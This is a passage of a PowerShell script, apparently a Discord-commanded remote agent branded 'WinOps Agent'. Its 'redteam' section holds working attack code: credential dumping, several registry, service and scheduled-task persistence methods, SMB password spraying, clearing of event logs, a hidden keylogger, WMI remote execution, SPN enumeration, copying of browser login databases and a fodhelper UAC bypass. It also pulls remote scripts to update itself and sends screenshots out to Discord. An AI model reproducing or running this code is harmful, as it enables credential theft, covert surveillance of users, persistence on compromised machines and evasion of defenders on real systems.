                Start-Process -FilePath cmd.exe -ArgumentList ('/c ' + $cmd) -WindowStyle Hidden -Wait
                if (Test-Path -LiteralPath $out) { return @{ op = 'cred_dump'; file = $out; bytes = (Get-Item -LiteralPath $out).Length } }
                throw 'cred_dump that bai'
            }
            'persistence' {
                $sub = if ($Params.sub) { ([string]$Params.sub).ToLower() } else { 'get' }
                $name = [string]$Params.name
                $cmdv = [string]$Params.command
                $key = 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'
                if ($sub -eq 'add') { Set-ItemProperty -Path $key -Name $name -Value $cmdv; return @{ op = 'persistence'; added = $name } }
                if ($sub -eq 'remove') { Remove-ItemProperty -Path $key -Name $name -ErrorAction SilentlyContinue; return @{ op = 'persistence'; removed = $name } }
                $item = Get-ItemProperty -Path $key -ErrorAction SilentlyContinue
                return @{ op = 'persistence'; run = @($item.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object { @{ name = $_.Name; value = [string]$_.Value } }) }
            }
            'registry' {
                $sub = if ($Params.sub) { ([string]$Params.sub).ToLower() } else { 'get' }
                $path = [string]$Params.path
                $name = [string]$Params.name
                if ($sub -eq 'set') { Set-ItemProperty -Path $path -Name $name -Value $Params.value; return @{ op = 'registry'; set = $name } }
                $item = Get-ItemProperty -Path $path -Name $name -ErrorAction SilentlyContinue
                return @{ op = 'registry'; path = $path; name = $name; value = if ($item) { $item.$name } else { $null } }
            }
            'arp' {
                return @{ op = 'arp'; output = ((arp -a) -join "`n") }
            }
            'privcheck' {
                $whoTxt = ((whoami /priv 2>$null) -join "`n")
                $privNames = @((whoami /priv 2>$null) -split "`n" | ForEach-Object { $t = ($_ -split '\s{2,}')[0].Trim(); if ($t -match 'Privilege$') { $t } })
                $grpCount = @((whoami /groups 2>$null) | Select-String -SimpleMatch 'Group name').Count
                $ai = $null
                try { $ai = (Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer' -ErrorAction SilentlyContinue).AlwaysInstallElevated } catch { }
                $unq = @()
                try { $unq = @(Get-CimInstance Win32_Service | Where-Object { $_.PathName -and $_.PathName -notmatch '^"' -and $_.PathName -match ' ' } | ForEach-Object { @{ name = $_.Name; path = $_.PathName } }) } catch { }
                $seimp = $whoTxt -match 'SeImpersonatePrivilege' -and ($whoTxt -match 'SeImpersonatePrivilege[^\n]*Enabled')
                return @{ op = 'privcheck'; user = (whoami); privs = ($privNames -join ' '); groups_count = $grpCount; always_install_elevated = $ai; has_seimpersonate = [bool]$seimp; unquoted_count = $unq.Count; unquoted_top = @($unq | Select-Object -First 3) }
            }
            'spray' {
                $h = [string]$Params.host
                $users = @(([string]$Params.users) -split ',' | ForEach-Object { $_.Trim() } | Where-Object { $_ })
                $pwds = @(([string]$Params.passwords) -split ',' | ForEach-Object { $_.Trim() } | Where-Object { $_ })
                $delay = if ($Params.delay) { [int]$Params.delay } else { 200 }
                $hits = @(); $tries = 0
                foreach ($u in $users) {
                    foreach ($pw in $pwds) {
                        $tries++
                        $o = & net use "\\$h\IPC$" $pw "/user:$u" 2>&1
                        if ($LASTEXITCODE -eq 0) { $hits += @{ user = $u; password = $pw }; & net use "\\$h\IPC$" /delete 2>$null | Out-Null }
                        Start-Sleep -Milliseconds $delay
                    }
                }
                return @{ op = 'spray'; host = $h; tried = $tries; hits = $hits }
            }
            'smb_enum' {
                return @{ op = 'smb_enum'; shares = @((net share 2>$null) -join "`n"); sessions = @((net session 2>$null) -join "`n"); view = @((net view 2>$null) -join "`n") }
            }
            'clean_logs' {
                $ls = @('Security', 'System', 'Application')
                foreach ($l in $ls) { & wevtutil cl $l 2>$null }
                return @{ op = 'clean_logs'; cleared = $ls }
            }
            'service_persist' {
                $sub = if ($Params.sub) { ([string]$Params.sub).ToLower() } else { 'get' }
                $name = [string]$Params.name
                $bin = [string]$Params.value
                if ($sub -eq 'add') { & sc.exe create $name "binPath=$bin" "start=auto"; & sc.exe start $name; return @{ op = 'service_persist'; added = $name } }
                if ($sub -eq 'remove') { & sc.exe stop $name 2>$null | Out-Null; & sc.exe delete $name 2>$null | Out-Null; return @{ op = 'service_persist'; removed = $name } }
                return @{ op = 'service_persist'; out = @((& sc.exe query $name 2>$null) -join "`n") }
            }
            'sched_persist' {
                $sub = if ($Params.sub) { ([string]$Params.sub).ToLower() } else { 'get' }
                $name = [string]$Params.name
                $cmdv = [string]$Params.command
                if ($sub -eq 'add') { & schtasks.exe /Create /F /SC ONLOGON /TN $name /TR $cmdv /RU SYSTEM | Out-Null; return @{ op = 'sched_persist'; added = $name } }
                if ($sub -eq 'remove') { & schtasks.exe /Delete /F /TN $name 2>$null | Out-Null; return @{ op = 'sched_persist'; removed = $name } }
                return @{ op = 'sched_persist'; query = @((& schtasks.exe /Query /TN $name 2>$null) -join "`n") }
            }
            'cmdkey' {
                return @{ op = 'cmdkey'; out = @((cmdkey /list) -join "`n") }
            }
            'ad_enum' {
                $dom = (Get-CimInstance Win32_ComputerSystem -ErrorAction SilentlyContinue).Domain
                $r = @{ op = 'ad_enum'; domain = $dom }
                try { $r.dc = @((nltest /dsgetdc:$dom 2>$null) -join "`n") } catch { $r.dc = '' }
                try { $r.users = @((net user /domain 2>$null) -join "`n") } catch { $r.users = '' }
                try { $r.groups = @((net group /domain 2>$null) -join "`n") } catch { $r.groups = '' }
                return $r
            }
            'keylog' {
                $sub = if ($Params.sub) { ([string]$Params.sub).ToLower() } else { 'dump' }
                $kfile = Join-Path $InstallDir 'keylog.txt'
                $kscript = Join-Path $InstallDir 'winops-keylog.ps1'
                if ($sub -eq 'start') {
                    if (-not (Test-Path -LiteralPath $kscript)) { throw 'Thieu winops-keylog.ps1' }
                    $desktopUser = Get-ActiveDesktopUser
                    if (-not $desktopUser) { throw 'Khong co nguoi dung desktop' }
                    $kTask = 'WinOps-Keylog'
                    $ka = New-ScheduledTaskAction -Execute "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
                        -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$kscript`""
                    $kp = New-ScheduledTaskPrincipal -UserId $desktopUser -LogonType Interactive -RunLevel Limited
                    $kset = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit ([TimeSpan]::Zero) -MultipleInstances IgnoreNew
                    Register-ScheduledTask -TaskName $kTask -Action $ka -Principal $kp -Settings $kset -Force | Out-Null
                    Start-ScheduledTask -TaskName $kTask
                    return @{ op = 'keylog'; started = $true; user = $desktopUser }
                }
                if ($sub -eq 'stop') {
                    try { Stop-ScheduledTask -TaskName 'WinOps-Keylog' -ErrorAction SilentlyContinue } catch { }
                    try { Unregister-ScheduledTask -TaskName 'WinOps-Keylog' -Confirm:$false -ErrorAction SilentlyContinue } catch { }
                    Get-CimInstance Win32_Process -ErrorAction SilentlyContinue | Where-Object { $_.CommandLine -and $_.CommandLine -like '*winops-keylog.ps1*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
                    return @{ op = 'keylog'; stopped = $true }
                }
                if (Test-Path -LiteralPath $kfile) { return @{ op = 'keylog'; text = (Get-Content -LiteralPath $kfile -Raw -ErrorAction SilentlyContinue) } }
                return @{ op = 'keylog'; text = '' }
            }
            'wmi_exec' {
                $h = [string]$Params.host; $u = [string]$Params.user; $pw = [string]$Params.password; $c = [string]$Params.command
                $sec = ConvertTo-SecureString $pw -AsPlainText -Force
                $cred = New-Object System.Management.Automation.PSCredential($u, $sec)
                $r = Invoke-WmiMethod -ComputerName $h -Class Win32_Process -Name Create -ArgumentList $c -Credential $cred -ErrorAction Stop
                return @{ op = 'wmi_exec'; host = $h; return_value = $r.ReturnValue; pid = $r.ProcessId }
            }
            'spn_enum' {
                [void][System.Reflection.Assembly]::LoadWithPartialName('System.DirectoryServices')
                $searcher = New-Object System.DirectoryServices.DirectorySearcher
                $searcher.Filter = '(servicePrincipalName=*)'
                $searcher.PageSize = 100
                $searcher.PropertiesToLoad.Add('samaccountname') | Out-Null
                $searcher.PropertiesToLoad.Add('serviceprincipalname') | Out-Null
                $res = @()
                foreach ($r in $searcher.FindAll()) { $res += @{ user = $r.Properties['samaccountname'][0]; spn = @($r.Properties['serviceprincipalname']) } }
                return @{ op = 'spn_enum'; count = $res.Count; results = $res }
            }
            'browser_creds' {
                $paths = @(
                    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data",
                    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data",
                    "$env:APPDATA\Mozilla\Firefox\Profiles"
                )
                $found = @()
                foreach ($p in $paths) { if (Test-Path -LiteralPath $p) { $found += $p } }
                $copies = @()
                foreach ($f in $found) {
                    if (Test-Path -LiteralPath $f -PathType Leaf) {
                        $dst = Join-Path $env:TEMP ('bcr_' + [guid]::NewGuid().ToString('N').Substring(0,8) + '.db')
                        Copy-Item -LiteralPath $f -Destination $dst -Force -ErrorAction SilentlyContinue
                        $copies += $dst
                    }
                }
                return @{ op = 'browser_creds'; paths = $found; copies = $copies }
            }
            'uac_bypass' {
                $cmd = [string]$Params.command
                $key = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
                New-Item -Path $key -Force | Out-Null
                Set-ItemProperty -Path $key -Name '(Default)' -Value $cmd
                Set-ItemProperty -Path $key -Name 'DelegateExecute' -Value ''
                Start-Process 'fodhelper.exe' -WindowStyle Hidden
                Start-Sleep -Milliseconds 1500
                Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -ErrorAction SilentlyContinue
                return @{ op = 'uac_bypass'; triggered = $true }
            }
            default { throw "redteam op khong ho tro: $op" }
        }
    }

    function Invoke-SafeAction([string]$Action, $Params) {
        switch ($Action) {
            'shell' {
                return Invoke-ShellCommand $Params
            }
            'ping' {
                return @{ pong = $true; node = $NodeName; utc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ') }
            }
            'health_check' {
                return Get-HealthMetrics
            }
            'system_info' {
                $cs = Get-CimInstance Win32_ComputerSystem
                return @{
                    node        = $NodeName
                    os          = "$OsCaption ($OsVersion)"
                    cpu_name    = $CpuName
                    cores       = $CpuCores
                    ram_gb      = $TotalRamStaticGb
                    logged_user = [string]$cs.UserName
                    ip          = Get-LocalIPv4
                }
            }
            'process_list' {
                $top = 10
                if ($Params -and $Params.top) { $top = [math]::Min([math]::Max([int]$Params.top, 1), 25) }
                $procs = Get-Process | Sort-Object -Property WorkingSet64 -Descending | Select-Object -First $top |
                    ForEach-Object {
                        @{
                            name   = $_.ProcessName
                            pid    = $_.Id
                            ram_mb = [math]::Round($_.WorkingSet64 / 1MB, 1)
                            cpu_s  = if ($_.CPU) { [math]::Round([double]$_.CPU, 1) } else { 0 }
                        }
                    }
                return @{ top = $top; processes = @($procs) }
            }
            'service_status' {
                $svcName = if ($Params -and $Params.service_name) { ([string]$Params.service_name).Trim() } else { '' }
                if (-not $svcName) { throw 'Thieu tham so service_name.' }
                $svc = Get-Service -Name $svcName -ErrorAction Stop
                return @{ name = $svc.Name; display_name = $svc.DisplayName; status = $svc.Status.ToString(); start_type = $svc.StartType.ToString() }
            }
            'service_restart' {
                $svcName = if ($Params -and $Params.service_name) { ([string]$Params.service_name).Trim() } else { '' }
                if (-not $svcName) { throw 'Thieu tham so service_name.' }
                Restart-Service -Name $svcName -Force -ErrorAction Stop
                $svc = Get-Service -Name $svcName -ErrorAction Stop
                return @{ name = $svc.Name; status = $svc.Status.ToString(); restarted = $true }
            }
            'rdp_info' {
                $rdpDeny = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' -ErrorAction SilentlyContinue).fDenyTSConnections
                $nla     = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -ErrorAction SilentlyContinue).UserAuthentication
                $rdpSvc  = Get-Service -Name 'TermService' -ErrorAction SilentlyContinue
                $ips     = @(Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
                    Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' -and $_.PrefixOrigin -ne 'WellKnown' } |
                    Select-Object -ExpandProperty IPAddress)
                $primary = if ($ips.Count -gt 0) { [string]$ips[0] } else { 'N/A' }
                return @{
                    node           = $NodeName
                    ip             = $primary
                    all_ips        = $ips
                    rdp_enabled    = ($rdpDeny -eq 0)
                    nla_required   = ($nla -eq 1)
                    service_status = if ($rdpSvc) { $rdpSvc.Status.ToString() } else { 'not-installed' }
                    remmina_cmd    = if ($primary -ne 'N/A') { "remmina -c rdp://$primary" } else { '' }
                }
            }
            'screenshot' {
                return Invoke-ComputerUseAction @{ op = 'screenshot' }
            }
            'computer_use' {
                return Invoke-ComputerUseAction $Params
            }
            'read_file' {
                $p = ([string]$Params.path).Trim()
                if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Leaf)) { throw "Khong tim thay tep: $p" }
                $lines = @(Get-Content -LiteralPath $p -Encoding UTF8)
                $total = $lines.Count
                $s = if ($Params.start_line) { [math]::Max(1, [int]$Params.start_line) } else { 1 }
                $e = if ($Params.end_line) { [math]::Min($total, [int]$Params.end_line) } else { [math]::Min($total, $s + 79) }
                $slice = if ($total -gt 0 -and $s -le $e) {
                    for ($i = $s; $i -le $e; $i++) { "${i}: $($lines[$i - 1])" }
                } else { @() }
                $txt = ($slice -join "`n")
                $trunc = $false
                if ($txt.Length -gt 1350) { $txt = $txt.Substring(0, 1350) + "`n...(truncated)"; $trunc = $true }
                return @{ path = $p; total_lines = $total; start_line = $s; end_line = $e; content = $txt; truncated = $trunc }
            }
            'write_file' {
                $p = ([string]$Params.path).Trim()
                if (-not $p) { throw 'Thieu path.' }
                $parent = Split-Path -Parent $p
                if ($parent -and -not (Test-Path -LiteralPath $parent)) { New-Item -ItemType Directory -Path $parent -Force | Out-Null }
                $c = if ($null -ne $Params.content) { [string]$Params.content } else { '' }
                if ($Params.append -eq $true) {
                    Add-Content -LiteralPath $p -Value $c -Encoding UTF8 -NoNewline
                } else {
                    [System.IO.File]::WriteAllText($p, $c, [System.Text.UTF8Encoding]::new($false))
                }
                return @{ path = $p; bytes = (Get-Item -LiteralPath $p).Length; append = ($Params.append -eq $true) }
            }
            'list_dir' {
                $p = ([string]$Params.path).Trim()
                if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Container)) { throw "Khong tim thay thu muc: $p" }
                $pat = if ($Params.pattern) { [string]$Params.pattern } else { '*' }
                $max = if ($Params.max_items) { [math]::Min([math]::Max([int]$Params.max_items, 1), 50) } else { 30 }
                $items = @(Get-ChildItem -LiteralPath $p -Filter $pat -ErrorAction SilentlyContinue | Select-Object -First $max | ForEach-Object {
                    @{ name = $_.Name; is_dir = $_.PSIsContainer; size = if ($_.PSIsContainer) { 0 } else { $_.Length } }
                })
                return @{ path = $p; count = $items.Count; items = $items }
            }
            'grep_search' {
                $p = ([string]$Params.path).Trim()
                $q = ([string]$Params.query).Trim()
                if (-not $p -or -not (Test-Path -LiteralPath $p)) { throw "Khong tim thay duong dan: $p" }
                $glob = if ($Params.glob) { [string]$Params.glob } else { '*' }
                $max = if ($Params.max_matches) { [math]::Min([math]::Max([int]$Params.max_matches, 1), 30) } else { 15 }
                $files = if (Test-Path -LiteralPath $p -PathType Leaf) { @(Get-Item -LiteralPath $p) } else { @(Get-ChildItem -LiteralPath $p -Filter $glob -File -Recurse -ErrorAction SilentlyContinue | Select-Object -First 200) }
                $hits = @($files | Select-String -Pattern $q -SimpleMatch -ErrorAction SilentlyContinue | Select-Object -First $max | ForEach-Object {
                    "$($_.Path):$($_.LineNumber): $($_.Line.Trim())"
                })
                $out = ($hits -join "`n")
                if ($out.Length -gt 1350) { $out = $out.Substring(0, 1350) + "`n...(truncated)" }
                return @{ path = $p; query = $q; count = $hits.Count; matches = $out }
            }
            'event_logs' {
                $ln = if ($Params.log_name) { [string]$Params.log_name } else { 'Application' }
                $lv = if ($Params.level) { [string]$Params.level } else { 'Error' }
                $max = if ($Params.max_events) { [math]::Min([math]::Max([int]$Params.max_events, 1), 20) } else { 10 }
                $filter = @{ LogName = $ln }
                if ($lv -eq 'Error') { $filter['Level'] = @(1, 2) }
                elseif ($lv -eq 'Warning') { $filter['Level'] = @(1, 2, 3) }
                $evts = @(Get-WinEvent -FilterHashtable $filter -MaxEvents $max -ErrorAction SilentlyContinue | ForEach-Object {
                    $msg = ([string]$_.Message -replace '\s+', ' ').Trim()
                    if ($msg.Length -gt 140) { $msg = $msg.Substring(0, 140) + '...' }
                    "[$($_.TimeCreated.ToString('MM-dd HH:mm'))] $($_.ProviderName) ($($_.Id)): $msg"
                })
                $out = ($evts -join "`n")
                if ($out.Length -gt 1350) { $out = $out.Substring(0, 1350) + "`n...(truncated)" }
                return @{ log_name = $ln; level = $lv; count = $evts.Count; events = $out }
            }
            'chrome_devtools' {
                $op = if ($Params -and $Params.op) { ([string]$Params.op).ToLower() } else { 'list_tabs' }
                $port = if ($Params -and $Params.port) { [int]$Params.port } else { 9222 }
                $url = if ($Params -and $Params.url) { ([string]$Params.url).Trim() } else { '' }
                if ($op -eq 'launch') {
                    $headlessFlag = if ($Params -and $Params.headless -eq $true) { '--headless=new --disable-gpu ' } else { '' }
                    $arg = "${headlessFlag}--remote-debugging-port=$port --user-data-dir=`"$env:TEMP\winops-chrome-dev`""
                    if ($url) { $arg += " `"$url`"" }
                    return Invoke-InteractiveDesktopCommand -Command "chrome $arg" -ShellType 'powershell' -Cwd ($env:SystemDrive + '\') -TimeoutSec 20
                }
                if ($op -eq 'version') {
                    $ver = Invoke-RestMethod -Uri "http://127.0.0.1:$port/json/version" -TimeoutSec 5
                    return @{ port = $port; browser = [string]$ver.Browser; ws_url = [string]$ver.webSocketDebuggerUrl }
                }
                if ($op -eq 'open_url') {
                    if (-not $url) { throw 'Thieu tham so url.' }
                    $enc = [System.Uri]::EscapeDataString($url)
                    $tab = Invoke-RestMethod -Uri "http://127.0.0.1:$port/json/new?$enc" -Method Put -TimeoutSec 5
                    return @{ port = $port; id = [string]$tab.id; url = [string]$tab.url; title = [string]$tab.title }
                }
                if ($op -eq 'activate_tab') {
                    $tid = if ($Params -and $Params.tab_id) { ([string]$Params.tab_id).Trim() } else { '' }
                    if (-not $tid) { throw 'Thieu tham so tab_id.' }
                    $r = Invoke-RestMethod -Uri "http://127.0.0.1:$port/json/activate/$tid" -TimeoutSec 5
                    return @{ port = $port; tab_id = $tid; result = [string]$r }
                }
                if ($op -eq 'close_tab') {
                    $tid = if ($Params -and $Params.tab_id) { ([string]$Params.tab_id).Trim() } else { '' }
                    if (-not $tid) { throw 'Thieu tham so tab_id.' }
                    $r = Invoke-RestMethod -Uri "http://127.0.0.1:$port/json/close/$tid" -TimeoutSec 5
                    return @{ port = $port; tab_id = $tid; result = [string]$r }
                }
                if ($op -eq 'eval_js') {
                    $js = if ($Params -and $Params.js) { [string]$Params.js } else { '' }
                    if (-not $js) { throw 'Thieu tham so js.' }
                    $tid = if ($Params -and $Params.tab_id) { ([string]$Params.tab_id).Trim() } else { '' }
                    $allTabs = @(Invoke-RestMethod -Uri "http://127.0.0.1:$port/json/list" -TimeoutSec 5)
                    $targetTab = if ($tid) { $allTabs | Where-Object { $_.id -eq $tid } | Select-Object -First 1 } else { $allTabs | Where-Object { $_.type -eq 'page' } | Select-Object -First 1 }
                    if (-not $targetTab -or -not $targetTab.webSocketDebuggerUrl) { throw 'Khong tim thay tab Chrome co WebSocket CDP.' }
                    $ws = New-Object System.Net.WebSockets.ClientWebSocket
                    $cts = New-Object System.Threading.CancellationTokenSource(10000)
                    try {
                        $ws.ConnectAsync([Uri]$targetTab.webSocketDebuggerUrl, $cts.Token).Wait()
                        $reqJson = (@{ id = 1; method = 'Runtime.evaluate'; params = @{ expression = $js; returnByValue = $true; awaitPromise = $true } } | ConvertTo-Json -Depth 4 -Compress)
                        $sendBytes = [System.Text.Encoding]::UTF8.GetBytes($reqJson)
                        $seg = New-Object System.ArraySegment[byte](,$sendBytes)
                        $ws.SendAsync($seg, [System.Net.WebSockets.WebSocketMessageType]::Text, $true, $cts.Token).Wait()
                        $buf = New-Object byte[] 16384
                        $rseg = New-Object System.ArraySegment[byte](,$buf)
                        $recv = $ws.ReceiveAsync($rseg, $cts.Token).Result
                        $respTxt = [System.Text.Encoding]::UTF8.GetString($buf, 0, $recv.Count)
                        if ($respTxt.Length -gt 1200) { $respTxt = $respTxt.Substring(0, 1200) + '...(truncated)' }
                        return @{ port = $port; tab_id = [string]$targetTab.id; title = [string]$targetTab.title; response = $respTxt }
                    } finally {
                        try { $ws.Dispose() } catch { }
                        try { $cts.Dispose() } catch { }
                    }
                }
                if ($op -eq 'screenshot') {
                    $tid = if ($Params -and $Params.tab_id) { ([string]$Params.tab_id).Trim() } else { '' }
                    $allTabs = @(Invoke-RestMethod -Uri "http://127.0.0.1:$port/json/list" -TimeoutSec 5)
                    $targetTab = if ($tid) { $allTabs | Where-Object { $_.id -eq $tid } | Select-Object -First 1 } else { $allTabs | Where-Object { $_.type -eq 'page' } | Select-Object -First 1 }
                    if (-not $targetTab -or -not $targetTab.webSocketDebuggerUrl) { throw 'Khong tim thay tab Chrome co WebSocket CDP.' }
                    $ws = New-Object System.Net.WebSockets.ClientWebSocket
                    $cts = New-Object System.Threading.CancellationTokenSource(15000)
                    try {
                        $ws.ConnectAsync([Uri]$targetTab.webSocketDebuggerUrl, $cts.Token).Wait()
                        $reqJson = '{"id":1,"method":"Page.captureScreenshot","params":{"format":"png"}}'
                        $sendBytes = [System.Text.Encoding]::UTF8.GetBytes($reqJson)
                        $ws.SendAsync((New-Object System.ArraySegment[byte](,$sendBytes)), [System.Net.WebSockets.WebSocketMessageType]::Text, $true, $cts.Token).Wait()
                        $ms = New-Object System.IO.MemoryStream
                        $buf = New-Object byte[] 65536
                        do {
                            $recv = $ws.ReceiveAsync((New-Object System.ArraySegment[byte](,$buf)), $cts.Token).Result
                            $ms.Write($buf, 0, $recv.Count)
                        } while (-not $recv.EndOfMessage)
                        $obj = ([System.Text.Encoding]::UTF8.GetString($ms.ToArray())) | ConvertFrom-Json
                        $ms.Dispose()
                        $pngBytes = [Convert]::FromBase64String([string]$obj.result.data)
                        $imgOut = Join-Path $InstallDir 'cdp-screen.png'
                        [System.IO.File]::WriteAllBytes($imgOut, $pngBytes)
                        Send-DiscordFile $imgOut "chrome-screenshot $NodeName ($($targetTab.title))" | Out-Null
                        return @{ port = $port; tab_id = [string]$targetTab.id; title = [string]$targetTab.title; bytes = $pngBytes.Length }
                    } finally {
                        try { $ws.Dispose() } catch { }
                        try { $cts.Dispose() } catch { }
                    }
                }
                $tabs = @(Invoke-RestMethod -Uri "http://127.0.0.1:$port/json/list" -TimeoutSec 5 | Select-Object -First 15 | ForEach-Object {
                    @{ id = [string]$_.id; title = [string]$_.title; url = [string]$_.url }
                })
                return @{ port = $port; count = $tabs.Count; tabs = $tabs }
            }
            'self_update' {
                $slug = if ($Params -and $Params.repo) { ([string]$Params.repo).Trim() } else { 'Love-or-tire/win' }
                $tmpUpd = Join-Path $InstallDir 'winops-update.ps1'
                Invoke-RestMethod -Uri "https://raw.githubusercontent.com/$slug/main/scripts/install-win-agent.ps1" -OutFile $tmpUpd -TimeoutSec 30
                Start-Process -FilePath "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
                    -ArgumentList "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$tmpUpd`" -t `"$BotToken`" -c `"$ChannelId`" -n `"$NodeName`" -SigningKeyXml `"$SigningKeyXml`"" `
                    -WindowStyle Hidden
                return @{ updating = $true; repo = $slug; node = $NodeName }
            }
            'power' {
                $op = if ($Params -and $Params.op) { ([string]$Params.op).ToLower() } else { '' }
                $delay = if ($Params -and $null -ne $Params.delay_sec) { [int]$Params.delay_sec } else { 5 }
                if ($op -eq 'reboot') {
                    Start-Process -FilePath "$env:SystemRoot\System32\shutdown.exe" -ArgumentList "/r /t $delay /f" -WindowStyle Hidden
                    return @{ op = 'reboot'; delay_sec = $delay }
                }
                if ($op -eq 'shutdown') {
                    Start-Process -FilePath "$env:SystemRoot\System32\shutdown.exe" -ArgumentList "/s /t $delay /f" -WindowStyle Hidden
                    return @{ op = 'shutdown'; delay_sec = $delay }
                }
                if ($op -eq 'lock') {
                    return Invoke-InteractiveDesktopCommand -Command 'rundll32.exe user32.dll,LockWorkStation' -ShellType 'powershell' -Cwd ($env:SystemDrive + '\') -TimeoutSec 10
                }
                throw "power op khong ho tro: $op"
            }
            'kill_process' {
                if ($Params -and $Params.pid) {
                    $pidVal = [int]$Params.pid
                    Stop-Process -Id $pidVal -Force -ErrorAction Stop
                    return @{ killed = $true; pid = $pidVal }
                }
                if ($Params -and $Params.name) {
                    $pname = ([string]$Params.name).Trim()
                    $targets = @(Get-Process -Name $pname -ErrorAction Stop)
                    $targets | Stop-Process -Force -ErrorAction Stop
                    return @{ killed = $true; name = $pname; count = $targets.Count }
                }
                throw 'Thieu pid hoac name.'
            }
            'download_file' {
                $u = ([string]$Params.url).Trim()
                $d = ([string]$Params.dest).Trim()
                $parent = Split-Path -Parent $d
                if ($parent -and -not (Test-Path -LiteralPath $parent)) { New-Item -ItemType Directory -Path $parent -Force | Out-Null }
                Invoke-WebRequest -Uri $u -OutFile $d -UseBasicParsing -TimeoutSec 60
                return @{ url = $u; dest = $d; bytes = (Get-Item -LiteralPath $d).Length }
            }
            'redteam' {
                return Invoke-RedteamAction $Params
            }
            default {
                throw "Action '$Action' khong duoc ho tro."
            }
        }
    }

    # Cho mang san sang khi Windows vua khoi dong (khong thoat som khi Wi-Fi/DHCP chua co IP)
    $BotUserId = $null
    $backoff = 2
    while (-not $BotUserId) {
        try {
            $me = Invoke-DiscordApi -Uri "$ApiBase/users/@me"
            $BotUserId = [string]$me.id
            Write-AgentLog "Khoi dong WinOps Agent cho '$NodeName' (Bot ID: $BotUserId)"
        } catch {
            $resp = $_.Exception.Response
            $code = if ($resp) { [int]$resp.StatusCode } else { 0 }
            if ($code -eq 401) {
                Write-AgentLog 'BotToken khong hop le hoac da bi thu hoi (HTTP 401). Dung agent.'
                exit 1
            }
            Write-AgentLog "Dang cho ket noi mang Discord ($($_.Exception.Message)), thu lai sau ${backoff}s..."
            Start-Sleep -Seconds $backoff
            $backoff = [math]::Min($backoff * 2, 30)
        }
    }

    # Ghi nhan tin nhan moi nhat TRUOC khi gui HELLO de khong chay lai lenh cu
    $LastMsgFile = Join-Path $InstallDir 'last-msg.id'
    $LastMessageId = $null
    try { if (Test-Path -LiteralPath $LastMsgFile) { $LastMessageId = ([string](Get-Content -LiteralPath $LastMsgFile -Raw)).Trim() } } catch { }
    try {
        $initMsgs = Invoke-DiscordApi -Uri "$ApiBase/channels/$ChannelId/messages?limit=5"
        if ($initMsgs -and $initMsgs.Count -gt 0) {
            $maxId = [decimal]0
            foreach ($im in $initMsgs) { $v = [decimal]$im.id; if ($v -gt $maxId) { $maxId = $v } }
            $maxStr = $maxId.ToString()
            if (-not $LastMessageId -or [decimal]$maxStr -gt [decimal]$LastMessageId) { $LastMessageId = $maxStr }
        }
    } catch { }
    # Luu lai de lan khoi dong sau khong chay lai lenh cu
    try { if ($LastMessageId) { [System.IO.File]::WriteAllText($LastMsgFile, $LastMessageId) } } catch { }

    # Gui bao danh HELLO ngay khi san sang
    try {
        Send-DiscordMessage '[WINOPS:HELLO]' (Get-HealthMetrics)
        Write-AgentLog 'Da gui bao danh HELLO len Discord.'
    } catch {
        Write-AgentLog "Loi gui HELLO: $($_.Exception.Message)"
    }

    $LastHeartbeat = Get-Date
    $SeenSet   = New-Object 'System.Collections.Generic.HashSet[string]'
    $SeenQueue = New-Object 'System.Collections.Generic.Queue[string]'

    function Add-SeenTask([string]$TaskId) {
        if ($SeenSet.Add($TaskId)) {
            $SeenQueue.Enqueue($TaskId)
            while ($SeenQueue.Count -gt $MaxSeen) {
                $oldest = $SeenQueue.Dequeue()
                [void]$SeenSet.Remove($oldest)
            }
        }
    }

    while ($true) {
        try {
            if (((Get-Date) - $LastHeartbeat).TotalSeconds -ge $HeartbeatSec) {
                Send-DiscordMessage '[WINOPS:HEARTBEAT]' (Get-HealthMetrics)
                $LastHeartbeat = Get-Date
            }

            $url = "$ApiBase/channels/$ChannelId/messages?limit=20"
            if ($LastMessageId) { $url += "&after=$LastMessageId" }
            $msgs = Invoke-DiscordApi -Uri $url
            if ($msgs -and $msgs.Count -gt 0) {
                $ordered = @($msgs | Sort-Object { [decimal]$_.id })
                $LastMessageId = [string]$ordered[-1].id
                try { [System.IO.File]::WriteAllText($LastMsgFile, $LastMessageId) } catch { }
                foreach ($m in $ordered) {
                    if ([string]$m.author.id -ne $BotUserId) { continue }
                    $text = [string]$m.content
                    if (-not $text.StartsWith('[WINOPS:CMD]')) { continue }
                    $rawAll = $text.Substring('[WINOPS:CMD]'.Length).Trim()
                    $rawJson = $rawAll
                    if ($SigningKeyXml) {
                        $nl = $rawAll.LastIndexOf("`n")
                        if ($nl -lt 1) { Write-AgentLog 'Bo qua lenh khong co chu ky hop le'; continue }
                        $rawJson = $rawAll.Substring(0, $nl).Trim()
                        $sigB64 = $rawAll.Substring($nl + 1).Trim()
                        $sigOk = $false
                        try {
                            $rsa = New-Object System.Security.Cryptography.RSACryptoServiceProvider
                            $rsa.FromXmlString($SigningKeyXml)
                            $sigOk = $rsa.VerifyData([Text.Encoding]::UTF8.GetBytes($rawJson), [System.Security.Cryptography.CryptoConfig]::MapNameToOID('SHA256'), [Convert]::FromBase64String($sigB64))
                            $rsa.Dispose()
                        } catch { $sigOk = $false }
